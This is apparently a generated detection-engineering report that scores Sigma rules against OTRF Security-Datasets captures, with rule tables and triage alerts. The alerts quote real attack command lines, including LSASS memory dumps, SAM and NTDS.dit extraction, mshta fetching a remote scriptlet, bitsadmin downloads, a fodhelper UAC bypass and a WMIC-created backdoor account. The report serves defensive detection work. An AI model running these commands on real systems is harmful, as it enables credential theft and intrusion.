# Detection report

Generated 2026-12-18 by `python -m soclab run`. Data: OTRF Security-Datasets (Sysmon + Windows Security), see `datasets.yaml`.

Sigma rules: 17 (17 fired on their own technique at least once).

## Development set (rules were written against these captures)

- Events analysed: 36,193
- Attack captures detected: 12/12 (100%)
- ATT&CK techniques detected: 13/13 (100%)
- Alerts: 26, of which 0 outside the expected technique (review queue)

| Capture | Scenario | Expected | Detected | Missed | Alerts |
|---|---|---|---|---|---|
| `psh_lsass_memory_dump_comsvcs` | LSASS memory dump with rundll32 + comsvcs.dll MiniDump | T1003.001 | T1003.001 | — | 3 |
| `cmd_sam_copy_esentutl` | Copy of the SAM hive from a shadow copy with esentutl | T1003.002 | T1003.002 | — | 1 |
| `empire_shell_reg_dump_sam` | SAM hive export with reg save from an Empire agent | T1003.002 | T1003.002 | — | 1 |
| `cmd_dumping_ntds_dit_file_ntdsutil` | NTDS.dit extraction on a domain controller with ntdsutil IFM | T1003.003 | T1003.003 | — | 1 |
| `cmd_mshta_vbscript_execute_psh` | mshta running inline VBScript that launches PowerShell | T1218.005 | T1218.005 | — | 2 |
| `cmd_bitsadmin_download_psh_script` | File download with bitsadmin /transfer | T1197 | T1197 | — | 1 |
| `cmd_netsh_fw_mod_open_ports` | Inbound allow rule added to the Windows firewall with netsh | T1686.003 | T1686.003 | — | 1 |
| `empire_schtasks_creation_standard_user` | Scheduled task that runs hidden PowerShell every day | T1053.005 | T1053.005 | — | 2 |
| `empire_persistence_registry_modification_run_keys_elevated_user` | Run key persistence written by PowerShell | T1547.001 | T1547.001 | — | 1 |
| `empire_uac_shellapi_fodhelper` | UAC bypass through the ms-settings handler and fodhelper.exe | T1548.002, T1059.001 | T1059.001, T1548.002 | — | 7 |
| `empire_shell_net_localgroup_administrators` | Enumeration of the local Administrators group | T1069.001 | T1069.001 | — | 2 |
| `empire_wmic_add_user_backdoor` | Remote WMIC process creation that adds a local backdoor account | T1047, T1136.001 | T1047, T1136.001 | — | 4 |

## Hold-out set (captures never opened while writing the rules)

- Events analysed: 224,681
- Attack captures detected: 7/12 (58%)
- ATT&CK techniques detected: 4/9 (44%)
- Alerts: 15, of which 5 outside the expected technique (review queue)

| Capture | Scenario | Expected | Detected | Missed | Alerts |
|---|---|---|---|---|---|
| `cmd_lsass_memory_dumpert_syscalls` | LSASS dump with Dumpert (direct system calls) | T1003.001 | T1003.001 | — | 2 |
| `rdp_interactive_taskmanager_lsass_dump` | LSASS dump from Task Manager over RDP | T1003.001 | T1003.001 | — | 3 |
| `empire_mimikatz_logonpasswords` | Mimikatz sekurlsa::logonpasswords from an Empire agent | T1003.001 | T1003.001 | — | 1 |
| `empire_mimikatz_sam_access` | Mimikatz lsadump::sam | T1003.002 | — | T1003.002 | 0 |
| `cmd_dumping_ntds_dit_file_volume_shadow_copy` | NTDS.dit copied from a volume shadow copy | T1003.003 | — | T1003.003 | 1 |
| `psh_mshta_html_application_execution` | mshta running a local HTA file | T1218.005 | T1218.005 | — | 1 |
| `cmd_mshta_javascript_getobject_sct` | mshta inline JavaScript loading a remote scriptlet | T1218.005 | T1218.005 | — | 1 |
| `empire_persistence_registry_modification_run_keys_standard_user` | Run key persistence in HKCU from an Empire agent | T1547.001 | T1547.001 | — | 1 |
| `empire_schtasks_creation_execution_elevated_user` | Scheduled task created and run as an elevated user | T1053.005 | T1053.005 | — | 1 |
| `empire_wmi_local_event_subscriptions_elevated_user` | WMI event subscription persistence (no rule yet) | T1546.003 | — | T1546.003 | 4 |
| `psh_cmstp_execution_bypassuac` | UAC bypass with cmstp.exe and an INF file (no rule yet) | T1218.003 | — | T1218.003 | 0 |
| `cmd_userinitmprlogonscript_batch` | Logon script persistence through UserInitMprLogonScript (no rule yet) | T1037.001 | — | T1037.001 | 0 |

## Rules (all captures)

| Rule | Level | Technique | Alerts | On target | To review |
|---|---|---|---|---|---|
| LSASS Memory Dump via comsvcs.dll MiniDump | critical | T1003.001 | 1 | 1 | 0 |
| Suspicious Process Access to LSASS | high | T1003.001 | 11 | 8 | 3 |
| SAM or SYSTEM Hive Export from the Command Line | high | T1003.002 | 3 | 2 | 1 |
| NTDS.dit Extraction with ntdsutil | critical | T1003.003 | 1 | 1 | 0 |
| Remote Process Creation with WMIC | high | T1047 | 1 | 1 | 0 |
| Scheduled Task Created (Security 4698) | low | T1053.005 | 1 | 1 | 0 |
| Scheduled Task Created to Run PowerShell or a Script Host | medium | T1053.005 | 2 | 2 | 0 |
| Hidden PowerShell with an Encoded Command | high | T1059.001 | 3 | 2 | 1 |
| Local Administrators Group Enumeration with Net | low | T1069.001 | 2 | 2 | 0 |
| Local User Account Created with Net | high | T1136.001 | 2 | 2 | 0 |
| User Account Created (Security 4720) | medium | T1136.001 | 1 | 1 | 0 |
| File Download with Bitsadmin | medium | T1197 | 1 | 1 | 0 |
| Mshta Executing Inline Script or Spawning a Shell | high | T1218.005 | 4 | 4 | 0 |
| Run Key Value Set by a Script Host or Shell | high | T1547.001 | 2 | 2 | 0 |
| Auto-Elevated fodhelper Spawning a Shell | critical | T1548.002 | 1 | 1 | 0 |
| UAC Bypass via ms-settings Handler (fodhelper / computerdefaults) | high | T1548.002 | 4 | 4 | 0 |
| Inbound Firewall Allow Rule Added with Netsh | medium | T1686.003 | 1 | 1 | 0 |

## Alerts for triage

### `cmd_bitsadmin_download_psh_script`

- **[MEDIUM] File Download with Bitsadmin** (T1197), event #117
  - Hostname: `WORKSTATION5`
  - User: `WORKSTATION5\wardog`
  - ParentImage: `C:\Windows\System32\cmd.exe`
  - Image: `C:\Windows\System32\bitsadmin.exe`
  - CommandLine: `bitsadmin.exe  /transfer /Download /priority Foreground https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics/T1197/…`

### `cmd_dumping_ntds_dit_file_ntdsutil`

- **[CRITICAL] NTDS.dit Extraction with ntdsutil** (T1003.003), event #6296
  - Hostname: `DC01.pandalab.com`
  - User: `PANDALAB\Administrator`
  - ParentImage: `C:\Windows\System32\cmd.exe`
  - Image: `C:\Windows\System32\ntdsutil.exe`
  - CommandLine: `ntdsutil  "ac i ntds" "ifm" "create full C:\Windows\Temp\ntds_T1003" q q`

### `cmd_dumping_ntds_dit_file_volume_shadow_copy`

- **[HIGH] SAM or SYSTEM Hive Export from the Command Line** (T1003.002), event #15504
  - Hostname: `DC01.pandalab.com`
  - User: `PANDALAB\Administrator`
  - ParentImage: `C:\Windows\System32\cmd.exe`
  - Image: `C:\Windows\System32\reg.exe`
  - CommandLine: `reg  save HKLM\SYSTEM C:\Windows\Temp\SYSTEM_HIVE`

### `cmd_lsass_memory_dumpert_syscalls`

- **[HIGH] Suspicious Process Access to LSASS** (T1003.001), event #50
  - Hostname: `WORKSTATION5`
  - SourceImage: `C:\Users\wardog\Desktop\Outflank-Dumpert.exe`
  - TargetImage: `C:\windows\system32\lsass.exe`
  - GrantedAccess: `0x1fffff`
- **[HIGH] Suspicious Process Access to LSASS** (T1003.001), event #52
  - Hostname: `WORKSTATION5`
  - SourceImage: `C:\Users\wardog\Desktop\Outflank-Dumpert.exe`
  - TargetImage: `C:\windows\system32\lsass.exe`
  - GrantedAccess: `0x1fffff`

### `cmd_mshta_javascript_getobject_sct`

- **[HIGH] Mshta Executing Inline Script or Spawning a Shell** (T1218.005), event #201
  - Hostname: `WORKSTATION5`
  - User: `WORKSTATION5\wardog`
  - ParentImage: `C:\Windows\System32\cmd.exe`
  - Image: `C:\Windows\System32\mshta.exe`
  - CommandLine: `mshta.exe  javascript:a=(GetObject('script:https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics/T1218.005/src/mshta…`

### `cmd_mshta_vbscript_execute_psh`

- **[HIGH] Mshta Executing Inline Script or Spawning a Shell** (T1218.005), event #274
  - Hostname: `WORKSTATION5`
  - User: `WORKSTATION5\wardog`
  - ParentImage: `C:\Windows\System32\cmd.exe`
  - Image: `C:\Windows\System32\mshta.exe`
  - CommandLine: `mshta  vbscript:Execute("CreateObject(""Wscript.Shell"").Run ""powershell -noexit -command Get-Service sysmon"":close")`
- **[HIGH] Mshta Executing Inline Script or Spawning a Shell** (T1218.005), event #397
  - Hostname: `WORKSTATION5`
  - User: `WORKSTATION5\wardog`
  - ParentImage: `C:\Windows\System32\mshta.exe`
  - Image: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
  - CommandLine: `"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -noexit -command Get-Service sysmon`

### `cmd_netsh_fw_mod_open_ports`

- **[MEDIUM] Inbound Firewall Allow Rule Added with Netsh** (T1686.003), event #1731
  - Hostname: `WORKSTATION5`
  - User: `WORKSTATION5\wardog`
  - ParentImage: `C:\Windows\System32\cmd.exe`
  - Image: `C:\Windows\System32\netsh.exe`
  - CommandLine: `netsh  advfirewall firewall add rule name="atomic testing" action=allow dir=in protocol=TCP localport=450`

### `cmd_sam_copy_esentutl`

- **[HIGH] SAM or SYSTEM Hive Export from the Command Line** (T1003.002), event #889
  - Hostname: `WORKSTATION5`
  - User: `WORKSTATION5\wardog`
  - ParentImage: `C:\Windows\System32\cmd.exe`
  - Image: `C:\Windows\System32\esentutl.exe`
  - CommandLine: `esentutl.exe  /y /vss C:\windows/system32/config/SAM /d C:\ProgramData\SAM`

### `empire_mimikatz_logonpasswords`

- **[HIGH] Suspicious Process Access to LSASS** (T1003.001), event #2450
  - Hostname: `WORKSTATION5.theshire.local`
  - SourceImage: `C:\windows\System32\WindowsPowerShell\v1.0\powershell.exe`
  - TargetImage: `C:\windows\system32\lsass.exe`
  - GrantedAccess: `0x1010`

### `empire_persistence_registry_modification_run_keys_elevated_user`

- **[HIGH] Run Key Value Set by a Script Host or Shell** (T1547.001), event #288
  - Hostname: `WORKSTATION5.mordor.local`
  - Image: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
  - TargetObject: `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\Updater`

### `empire_persistence_registry_modification_run_keys_standard_user`

- **[HIGH] Run Key Value Set by a Script Host or Shell** (T1547.001), event #203
  - Hostname: `WORKSTATION5.theshire.local`
  - Image: `C:\windows\System32\WindowsPowerShell\v1.0\powershell.exe`
  - TargetObject: `HKU\S-1-5-21-3125456671-949036322-3048627137-1104\Software\Microsoft\Windows\CurrentVersion\Run\Updater`

### `empire_schtasks_creation_execution_elevated_user`

- **[MEDIUM] Scheduled Task Created to Run PowerShell or a Script Host** (T1053.005), event #100
  - Hostname: `WORKSTATION5.theshire.local`
  - User: `THESHIRE\pgustavo`
  - ParentImage: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
  - Image: `C:\Windows\System32\schtasks.exe`
  - CommandLine: `"C:\windows\system32\schtasks.exe" /Create /F /RU system /SC ONLOGON /TN MordorElevated /TR "C:\Windows\System32\WindowsPowerShell\v1.0\pow…`

### `empire_schtasks_creation_standard_user`

- **[MEDIUM] Scheduled Task Created to Run PowerShell or a Script Host** (T1053.005), event #178
  - Hostname: `WORKSTATION5.theshire.local`
  - User: `THESHIRE\pgustavo`
  - ParentImage: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
  - Image: `C:\Windows\System32\schtasks.exe`
  - CommandLine: `"C:\windows\system32\schtasks.exe" /Create /F /SC DAILY /ST 09:00 /TN MordorSchtask /TR "C:\Windows\System32\WindowsPowerShell\v1.0\powersh…`
- **[LOW] Scheduled Task Created (Security 4698)** (T1053.005), event #333
  - Hostname: `WORKSTATION5.theshire.local`
  - TaskName: `\MordorSchtask`

### `empire_shell_net_localgroup_administrators`

- **[LOW] Local Administrators Group Enumeration with Net** (T1069.001), event #82
  - Hostname: `WORKSTATION5.theshire.local`
  - User: `THESHIRE\pgustavo`
  - ParentImage: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
  - Image: `C:\Windows\System32\net.exe`
  - CommandLine: `"C:\windows\system32\net.exe" localgroup Administrators`
- **[LOW] Local Administrators Group Enumeration with Net** (T1069.001), event #112
  - Hostname: `WORKSTATION5.theshire.local`
  - User: `THESHIRE\pgustavo`
  - ParentImage: `C:\Windows\System32\net.exe`
  - Image: `C:\Windows\System32\net1.exe`
  - CommandLine: `C:\windows\system32\net1 localgroup Administrators`

### `empire_shell_reg_dump_sam`

- **[HIGH] SAM or SYSTEM Hive Export from the Command Line** (T1003.002), event #226
  - Hostname: `WORKSTATION5.theshire.local`
  - User: `THESHIRE\pgustavo`
  - ParentImage: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
  - Image: `C:\Windows\System32\reg.exe`
  - CommandLine: `"C:\windows\system32\reg.exe" save HKLM\sam sam`

### `empire_uac_shellapi_fodhelper`

- **[CRITICAL] Auto-Elevated fodhelper Spawning a Shell** (T1548.002), event #1185
  - Hostname: `WORKSTATION5.theshire.local`
  - User: `THESHIRE\pgustavo`
  - ParentImage: `C:\Windows\System32\fodhelper.exe`
  - Image: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
  - CommandLine: `"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -NoP -NonI -W Hidden -c $x=$((gp HKCU:Software\Microsoft\Windows Update).Update…`
- **[HIGH] UAC Bypass via ms-settings Handler (fodhelper / computerdefaults)** (T1548.002), event #403
  - Hostname: `WORKSTATION5.theshire.local`
  - Image: `C:\windows\System32\WindowsPowerShell\v1.0\powershell.exe`
  - TargetObject: `HKU\S-1-5-21-3125456671-949036322-3048627137-1104_Classes\ms-settings\Shell\Open\command`
- **[HIGH] UAC Bypass via ms-settings Handler (fodhelper / computerdefaults)** (T1548.002), event #404
  - Hostname: `WORKSTATION5.theshire.local`
  - Image: `C:\windows\System32\WindowsPowerShell\v1.0\powershell.exe`
  - TargetObject: `HKU\S-1-5-21-3125456671-949036322-3048627137-1104_Classes\ms-settings\Shell\Open\command\DelegateExecute`
- **[HIGH] UAC Bypass via ms-settings Handler (fodhelper / computerdefaults)** (T1548.002), event #407
  - Hostname: `WORKSTATION5.theshire.local`
  - Image: `C:\windows\System32\WindowsPowerShell\v1.0\powershell.exe`
  - TargetObject: `HKU\S-1-5-21-3125456671-949036322-3048627137-1104_Classes\ms-settings\Shell\Open\command\(Default)`
- **[HIGH] Hidden PowerShell with an Encoded Command** (T1059.001), event #1185
  - Hostname: `WORKSTATION5.theshire.local`
  - User: `THESHIRE\pgustavo`
  - ParentImage: `C:\Windows\System32\fodhelper.exe`
  - Image: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
  - CommandLine: `"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -NoP -NonI -W Hidden -c $x=$((gp HKCU:Software\Microsoft\Windows Update).Update…`
- **[HIGH] Hidden PowerShell with an Encoded Command** (T1059.001), event #1811
  - Hostname: `WORKSTATION5.theshire.local`
  - User: `THESHIRE\pgustavo`
  - ParentImage: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
  - Image: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
  - CommandLine: `"C:\windows\System32\WindowsPowerShell\v1.0\powershell.exe" -NoP -NonI -W Hidden -enc SQBGACgAJABQAFMAVgBFAFIAUwBJAE8AbgBUAEEAQgBsAEUALgBQA…`
- **[HIGH] UAC Bypass via ms-settings Handler (fodhelper / computerdefaults)** (T1548.002), event #2497
  - Hostname: `WORKSTATION5.theshire.local`
  - Image: `C:\windows\System32\WindowsPowerShell\v1.0\powershell.exe`
  - TargetObject: `HKU\S-1-5-21-3125456671-949036322-3048627137-1104_Classes\ms-settings\Shell\Open\command`

### `empire_wmi_local_event_subscriptions_elevated_user`

- **[HIGH] Suspicious Process Access to LSASS** (T1003.001), event #4794
  - Hostname: `MORDORDC.theshire.local`
  - SourceImage: `C:\WindowsAzure\GuestAgent_2.7.41491.993_2020-09-04_183104\CollectGuestLogs.exe`
  - TargetImage: `C:\windows\system32\lsass.exe`
  - GrantedAccess: `0x1410`
- **[HIGH] Suspicious Process Access to LSASS** (T1003.001), event #65879
  - Hostname: `WORKSTATION5.theshire.local`
  - SourceImage: `C:\WindowsAzure\GuestAgent_2.7.41491.993_2020-09-04_183615\CollectGuestLogs.exe`
  - TargetImage: `C:\windows\system32\lsass.exe`
  - GrantedAccess: `0x1410`
- **[HIGH] Suspicious Process Access to LSASS** (T1003.001), event #76316
  - Hostname: `WORKSTATION6.theshire.local`
  - SourceImage: `C:\WindowsAzure\GuestAgent_2.7.41491.993_2020-09-04_183611\CollectGuestLogs.exe`
  - TargetImage: `C:\windows\system32\lsass.exe`
  - GrantedAccess: `0x1410`
- **[HIGH] Hidden PowerShell with an Encoded Command** (T1059.001), event #77312
  - Hostname: `WORKSTATION5.theshire.local`
  - User: `NT AUTHORITY\SYSTEM`
  - ParentImage: `C:\Windows\System32\wbem\WmiPrvSE.exe`
  - Image: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
  - CommandLine: `C:\windows\System32\WindowsPowerShell\v1.0\powershell.exe -NonI -W hidden -enc SQBGACgAJABQAFMAVgBFAFIAUwBJAE8ATgBUAGEAQgBMAGUALgBQAFMAVgBl…`

### `empire_wmic_add_user_backdoor`

- **[HIGH] Remote Process Creation with WMIC** (T1047), event #164
  - Hostname: `WORKSTATION5.theshire.local`
  - User: `THESHIRE\pgustavo`
  - ParentImage: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
  - Image: `C:\Windows\System32\wbem\WMIC.exe`
  - CommandLine: `"C:\windows\System32\Wbem\WMIC.exe" /node:WORKSTATION6 process call create "net user /add backdoor paw0rd1"`
- **[HIGH] Local User Account Created with Net** (T1136.001), event #413
  - Hostname: `WORKSTATION6.theshire.local`
  - User: `THESHIRE\pgustavo`
  - ParentImage: `C:\Windows\System32\wbem\WmiPrvSE.exe`
  - Image: `C:\Windows\System32\net.exe`
  - CommandLine: `net user /add backdoor paw0rd1`
- **[HIGH] Local User Account Created with Net** (T1136.001), event #590
  - Hostname: `WORKSTATION6.theshire.local`
  - User: `THESHIRE\pgustavo`
  - ParentImage: `C:\Windows\System32\net.exe`
  - Image: `C:\Windows\System32\net1.exe`
  - CommandLine: `C:\windows\system32\net1 user /add backdoor paw0rd1`
- **[MEDIUM] User Account Created (Security 4720)** (T1136.001), event #780
  - Hostname: `WORKSTATION6.theshire.local`
  - TargetUserName: `backdoor`

### `psh_lsass_memory_dump_comsvcs`

- **[CRITICAL] LSASS Memory Dump via comsvcs.dll MiniDump** (T1003.001), event #106
  - Hostname: `WORKSTATION5`
  - User: `WORKSTATION5\wardog`
  - ParentImage: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
  - Image: `C:\Windows\System32\rundll32.exe`
  - CommandLine: `"C:\Windows\System32\rundll32.exe" C:\windows\System32\comsvcs.dll MiniDump 756 C:\Users\wardog\AppData\Local\Temp\lsass-comsvcs.dmp full`
- **[HIGH] Suspicious Process Access to LSASS** (T1003.001), event #73
  - Hostname: `WORKSTATION5`
  - SourceImage: `C:\Windows\System32\rundll32.exe`
  - TargetImage: `C:\windows\system32\lsass.exe`
  - GrantedAccess: `0x1fffff`
- **[HIGH] Suspicious Process Access to LSASS** (T1003.001), event #75
  - Hostname: `WORKSTATION5`
  - SourceImage: `C:\Windows\System32\rundll32.exe`
  - TargetImage: `C:\windows\system32\lsass.exe`
  - GrantedAccess: `0x1410`

### `psh_mshta_html_application_execution`

- **[HIGH] Mshta Executing Inline Script or Spawning a Shell** (T1218.005), event #619
  - Hostname: `WORKSTATION5`
  - User: `WORKSTATION5\wardog`
  - ParentImage: `C:\Windows\System32\mshta.exe`
  - Image: `C:\Windows\System32\cmd.exe`
  - CommandLine: `"C:\Windows\System32\cmd.exe" /c calc.exe`

### `rdp_interactive_taskmanager_lsass_dump`

- **[HIGH] Suspicious Process Access to LSASS** (T1003.001), event #3988
  - Hostname: `WORKSTATION5.theshire.local`
  - SourceImage: `C:\windows\system32\taskmgr.exe`
  - TargetImage: `C:\windows\system32\lsass.exe`
  - GrantedAccess: `0x1410`
- **[HIGH] Suspicious Process Access to LSASS** (T1003.001), event #4926
  - Hostname: `WORKSTATION5.theshire.local`
  - SourceImage: `C:\windows\system32\taskmgr.exe`
  - TargetImage: `C:\windows\system32\lsass.exe`
  - GrantedAccess: `0x1fffff`
- **[HIGH] Suspicious Process Access to LSASS** (T1003.001), event #4936
  - Hostname: `WORKSTATION5.theshire.local`
  - SourceImage: `C:\windows\system32\taskmgr.exe`
  - TargetImage: `C:\windows\system32\lsass.exe`
  - GrantedAccess: `0x1fffff`
